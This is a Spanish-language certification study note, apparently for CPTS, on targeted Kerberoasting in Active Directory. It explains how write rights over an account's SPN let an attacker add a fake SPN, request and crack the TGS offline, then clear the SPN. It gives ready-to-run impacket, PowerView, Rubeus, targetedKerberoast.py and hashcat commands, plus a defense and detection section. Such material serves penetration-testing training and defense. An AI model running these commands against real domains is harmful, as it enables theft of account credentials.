---
titulo: "Targeted Kerberoasting: abusar de WriteSPN para kerberoastear cualquier cuenta"
tipo: técnica
certificacion: CPTS
area: Active Directory
fase: Credenciales
fecha: 2026-12-24
resumen: "Targeted Kerberoasting: con permiso de escritura sobre el SPN de otra cuenta (WriteSPN, GenericWrite, GenericAll) la vuelves kerberoasteable sin tocar su contraseña, crackeas su TGS offline y limpias. Por qué funciona, enumeración, explotación y defensa."
tags: [Active Directory, Kerberos, Kerberoasting, Credenciales]
---


El **Kerberoasting** clásico aprovecha que cualquier usuario del dominio puede pedir un ticket de servicio (**TGS**) para una cuenta con **SPN** (*Service Principal Name*), y que ese ticket va cifrado con la clave de la cuenta de servicio. Si la contraseña es débil, se crackea offline. El límite es evidente: solo funciona contra cuentas que **ya tienen** un SPN.

El **targeted Kerberoasting** quita ese límite. Si tienes permiso para **escribir el atributo `servicePrincipalName`** de otra cuenta, le pones un SPN falso tú mismo, la kerberoasteas, y luego borras el SPN. Conviertes en "kerberoasteable" a cualquier cuenta sobre la que tengas ese derecho —**sin tocar su contraseña**—, lo cual es mucho más sigiloso que resetearla.

## Kerberoasting en un párrafo

Cuando pides un TGS para un SPN, el KDC te devuelve un ticket cuya parte de servicio está cifrada con la **clave de largo plazo** de la cuenta propietaria del SPN (RC4 = su hash NT, o AES). El KDC no comprueba si realmente vas a usar el servicio, así que cualquier usuario autenticado puede pedir el ticket y llevárselo para romperlo offline. Tener un SPN es la **única** condición para ser roasteable.

## El giro: escribir el SPN

Si una cuenta **no** tiene SPN pero tú puedes **escribir su atributo `servicePrincipalName`**, el ataque es:

1. Le pones un SPN cualquiera (el valor da igual, solo tiene que respetar el formato `servicio/host`).
2. Pides su TGS: ya es roasteable.
3. Crackeas el hash offline.
4. **Borras el SPN** que pusiste, para dejarlo como estaba.

## Qué derechos lo permiten

Cualquiera de estos sobre la cuenta objetivo sirve, porque todos incluyen escribir el SPN:

- **GenericAll** (control total)
- **GenericWrite**
- **WriteProperty** sobre `servicePrincipalName`
- **WriteSPN** / **Validated-SPN** (el *self* de escritura de SPN)

## Enumeración

En **BloodHound**, la arista **WriteSPN** (o GenericWrite/GenericAll) desde una cuenta que controlas hacia otra es la señal. Para confirmarlo a mano:

**Desde Linux** (`dacledit.py` de impacket):

```bash
impacket-dacledit -action read -principal <usuario> -target <objetivo> -dc-ip 10.10.10.10 dominio.local/<usuario>:'<contraseña>'
```

Busca `WriteProperty` con *Object type* `Validated-SPN` (o GenericWrite/GenericAll).

**Desde Windows** (PowerView):

```powershell
$sid = (Get-DomainUser -Identity <usuario>).objectsid
Get-DomainObjectAcl -Identity <objetivo> -ResolveGUIDs | ?{$_.SecurityIdentifier -eq $sid}
```

## Explotación

**Desde Linux — todo en un comando** con [targetedKerberoast.py](https://github.com/ShutdownRepo/targetedKerberoast): pone el SPN, saca el hash y lo borra automáticamente.

```bash
python3 targetedKerberoast.py -d dominio.local -u <usuario> -p '<contraseña>' --request-user <objetivo> --dc-ip 10.10.10.10 -o objetivo.hash
```

Opciones útiles: `-H :<hash>` o `-k` (ccache) en vez de `-p`; `-D <dominio>` para kerberoastear **cruzando una confianza**.

**Desde Windows — semi-manual** con PowerView. Importante: **borra el SPN al terminar**.

```powershell
# 1. Poner un SPN falso
Set-DomainObject -Identity <objetivo> -Set @{serviceprincipalname='notahacker/LEGIT'} -Verbose
# 2a. Sacar el TGS con Rubeus...
.\Rubeus.exe kerberoast /user:<objetivo> /nowrap
# 2b. ...o solo con PowerView
$t = Get-DomainUser <objetivo> | Get-DomainSPNTicket
$t | Select-Object -ExpandProperty Hash
# 3. Borrar el SPN
Set-DomainObject -Identity <objetivo> -Clear serviceprincipalname -Verbose
```

**Crackear** el hash (RC4/etype 23 → modo 13100):

```bash
hashcat -m 13100 objetivo.hash /usr/share/wordlists/rockyou.txt
```

## Errores típicos

- **Dejarte el SPN puesto**: es un cambio en el directorio que no tiene por qué revertirse solo. Bórralo (paso 3) o `targetedKerberoast.py` lo hace por ti.
- **La cuenta solo soporta AES**: entonces el TGS no viene en RC4 (etype 23) sino en AES (etype 18), y el modo de hashcat es **19700**, no 13100. Más lento de romper.
- **`KRB_AP_ERR_SKEW`**: reloj desincronizado con el DC. `sudo ntpdate 10.10.10.10`.
- **SPN con formato inválido**: tiene que ser `servicio/host` (p. ej. `notahacker/LEGIT`); un valor arbitrario sin barra puede fallar.

## Defensa y detección

- **Contraseñas fuertes en cuentas de servicio** (25+ caracteres) o, mejor, **gMSA/MSA**, cuyas claves son largas y rotan solas: un TGS que no se puede crackear hace el ataque inútil.
- **Domain Admins sin SPN**: una cuenta muy privilegiada con SPN es el objetivo soñado; que no lo tenga.
- **Vigila los 4769** (TGS solicitado), sobre todo con cifrado **RC4 (`0x17`)**: un pico de una sola cuenta huele a Kerberoasting.
- **Audita la escritura de `servicePrincipalName`**: el *targeted* deja un rastro muy característico — un SPN que aparece y, segundos después, desaparece de una cuenta que nunca tuvo. Con auditoría de cambios en el directorio sobre ese atributo, se detecta.

## Referencias

- Sean Metcalf (ADSecurity): [Cracking Kerberos TGS Tickets Using Kerberoast](https://adsecurity.org/?p=2293).
- The Hacker Recipes: [Kerberoast](https://www.thehacker.recipes/ad/movement/kerberos/kerberoast).
- [ShutdownRepo/targetedKerberoast](https://github.com/ShutdownRepo/targetedKerberoast) y [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus), las herramientas de los ejemplos.
- HTB Academy: módulo [Active Directory Enumeration & Attacks](https://academy.hackthebox.com/course/preview/active-directory-enumeration--attacks).
